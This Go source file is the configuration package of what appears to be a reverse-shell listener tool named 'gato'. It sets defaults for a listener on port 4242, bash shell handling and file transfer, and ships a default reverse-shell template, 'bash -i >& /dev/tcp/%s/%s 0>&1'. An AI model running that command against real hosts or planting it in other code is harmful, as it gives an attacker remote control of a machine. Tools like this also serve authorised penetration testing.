package config

import (
	"fmt"
	"os"
	"path/filepath"

	"github.com/0xMoonrise/gato/internal/log"
	"github.com/BurntSushi/toml"
)

const ConfigFilename = `config.toml`

type Config struct {
	Listener  ListenerConfig  `toml:"listener"`
	Interface InterfaceConfig `toml:"interface"`
	Shell     ShellConfig     `toml:"shell"`
	Transfer  TransferConfig  `toml:"transfer"`
	Rever     ReverConfig     `toml:"revers"`
	Log       *log.Logger
}

type ListenerConfig struct {
	Host string `toml:"host"`
	Port string `toml:"port"`
}

type InterfaceConfig struct {
	Name string `toml:"name"`
}

type ShellConfig struct {
	Method  string `toml:"method"`
	Term    string `toml:"term"`
	Command string `toml:"command"`
}

type TransferConfig struct {
	Timeout   int `toml:"timeout"`
	PortStart int `toml:"port_start"`
}

type ReverConfig struct {
	Selected int      `toml:"selected"`
	Revers   []string `toml:"revers"`
}

func DefaultConfig() *Config {
	return &Config{
		Listener: ListenerConfig{
			Host: "0.0.0.0",
			Port: "4242",
		},
		Interface: InterfaceConfig{
			Name: "eth0",
		},
		Shell: ShellConfig{
			Method:  "auto",
			Term:    "xterm-256color",
			Command: "/bin/bash",
		},
		Transfer: TransferConfig{
			Timeout:   30,
			PortStart: 0,
		},
		Rever: ReverConfig{
			Selected: 1,
			Revers:   []string{"bash -i >& /dev/tcp/%s/%s 0>&1"},
		},
	}
}

func Load(path string) (*Config, error) {
	cfg := DefaultConfig()

	if path == "" {
		locations := []string{
			ConfigFilename,
			filepath.Join(os.Getenv("HOME"), ".config", "gato", ConfigFilename),
			filepath.Join("etc", "gato", ConfigFilename),
		}

		for _, loc := range locations {
			if _, err := os.Stat(loc); err == nil {
				path = loc
				break
			}
		}
	}

	if path != "" {
		if _, err := toml.DecodeFile(path, cfg); err != nil {
			return cfg, fmt.Errorf("error loading config: %w", err)
		}
	}

	cfg.Log = log.NewLogger(log.INFO)

	return cfg, nil
}
